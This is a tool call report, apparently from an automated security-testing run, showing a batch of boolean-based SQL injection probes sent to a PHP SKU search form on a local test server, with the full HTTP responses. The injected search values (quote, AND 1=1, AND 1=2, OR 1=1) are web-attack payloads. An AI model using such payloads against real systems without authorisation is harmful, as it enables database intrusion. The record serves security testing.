# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: sqli_boolean_error_batch
- **Call ID**: 3JWak1nF1uJNJJiblcXs0nXx2Ye

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_search.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    search={{PATH}}
paths: |-
    injecttest
    injecttest%27
    injecttest%27%20AND%20%271%27%3D%271
    injecttest%27%20AND%20%271%27%3D%272
    injecttest%27%20OR%20%271%27%3D%271
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] injecttest -> Status: 200, Size: 1495 bytes
[info] [3/5] injecttest%27%20AND%20%271%27%3D%271 -> Status: 200, Size: 340 bytes
[info] [4/5] injecttest%27%20AND%20%271%27%3D%272 -> Status: 200, Size: 340 bytes
[info] [5/5] injecttest%27%20OR%20%271%27%3D%271 -> Status: 200, Size: 340 bytes
[info] [2/5] injecttest%27 -> Status: 200, Size: 340 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2587816568.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: injecttest
Status: 200
Size: 1495 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:56:57 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1495

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
            <h2>Search Results</h2>
        <table border="1">
            <thead>
                <tr>
                    <th>ID</th>
                    <th>SKU</th>
                    <th>Name</th>
                    <th>Description</th>
                    <th>Details</th>
                    <th>Actions</th>
                </tr>
            </thead>
            <tbody>
                                    <tr>
                        <td>1</td>
                        <td>TESTINJECT1</td>
                        <td>injecttest</td>
                        <td>probe</td>
                        <td><a href="sku_product_detail.php?id=1">Details</a></td>
                        <td>
                            <form method="post" action="sku_delete.php" style="display:inline;">
                                <input type="hidden" name="id" value="1">
                                <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                            </form>
                        </td>
                    </tr>
                            </tbody>
        </table>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #3 ---
Path: injecttest%27%20AND%20%271%27%3D%271
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:56:57 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #4 ---
Path: injecttest%27%20AND%20%271%27%3D%272
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:56:57 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #5 ---
Path: injecttest%27%20OR%20%271%27%3D%271
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:56:57 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #2 ---
Path: injecttest%27
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 00:56:57 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      injecttest                                         200      1495      
[info] 3      injecttest%27%20AND%20%271%27%3D%271               200      340       
[info] 4      injecttest%27%20AND%20%271%27%3D%272               200      340       
[info] 5      injecttest%27%20OR%20%271%27%3D%271                200      340       
[info] 2      injecttest%27                                      200      340       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
